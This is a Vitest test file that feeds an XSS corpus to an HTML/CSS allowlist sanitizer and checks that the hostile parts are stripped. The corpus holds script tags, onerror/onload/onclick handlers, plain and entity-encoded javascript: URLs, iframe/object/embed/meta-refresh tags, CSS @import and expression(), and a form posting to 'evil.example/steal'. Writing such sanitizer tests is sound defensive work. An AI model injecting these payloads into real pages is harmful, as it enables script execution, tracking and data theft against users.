import { describe, expect, it } from "vitest";
import { sanitizeDesignHtml } from "@/design/sanitize";

describe("DesignKit HTML/CSS allowlist sanitizer (XSS corpus)", () => {
  it("strips all forbidden XSS tags, attributes, protocols, and unsafe CSS while keeping safe content", () => {
    const malicious = `
      <style>
        @import url("https://evil.example/x.css");
        .ok { background: var(--vk-color-surface); padding: var(--vk-space-4); }
        .bad1 { background-image: url("https://evil.example/track.png"); }
        .bad2 { width: expression(alert(1)); }
      </style>
      <script>alert('xss')</script>
      <base href="https://evil.example/">
      <meta http-equiv="refresh" content="0;url=https://evil.example/">
      <link rel="stylesheet" href="https://evil.example/a.css">
      <iframe src="https://evil.example"></iframe>
      <object data="https://evil.example/a.swf"></object>
      <embed src="https://evil.example/b.swf">
      <main class="ok">
        <h1>Kasir Warung</h1>
        <img src="https://evil.example/pic.jpg" onerror="alert(1)" alt="Produk">
        <img src="data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=" alt="Ikon aman">
        <svg onload="alert(2)"><rect width="10" height="10" /></svg>
        <a href="javascript:alert(3)" data-link="stok">Stok</a>
        <a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;:alert(4)">Entity</a>
        <form action="https://evil.example/steal"><button onclick="alert(5)" type="button">Bayar</button></form>
        <div style="color: var(--vk-color-text); background: url(https://evil.example/bg.png)">Aman</div>
      </main>
    `;

    const result = sanitizeDesignHtml(malicious);

    expect(result.html).not.toMatch(/<script/i);
    expect(result.html).not.toMatch(/onerror|onload|onclick/i);
    expect(result.html).not.toMatch(/javascript:/i);
    expect(result.html).not.toMatch(/<iframe|<object|<embed|<base|<meta|<link/i);
    expect(result.html).not.toMatch(/evil\.example/i);
    expect(result.html).not.toMatch(/@import|expression\(/i);
    expect(result.html).not.toMatch(/action=/i);

    expect(result.html).toContain("Kasir Warung");
    expect(result.html).toContain("Bayar");
    expect(result.html).toContain('data-vk-id="v');
    expect(result.sanitized.length).toBeGreaterThan(0);
  });
});

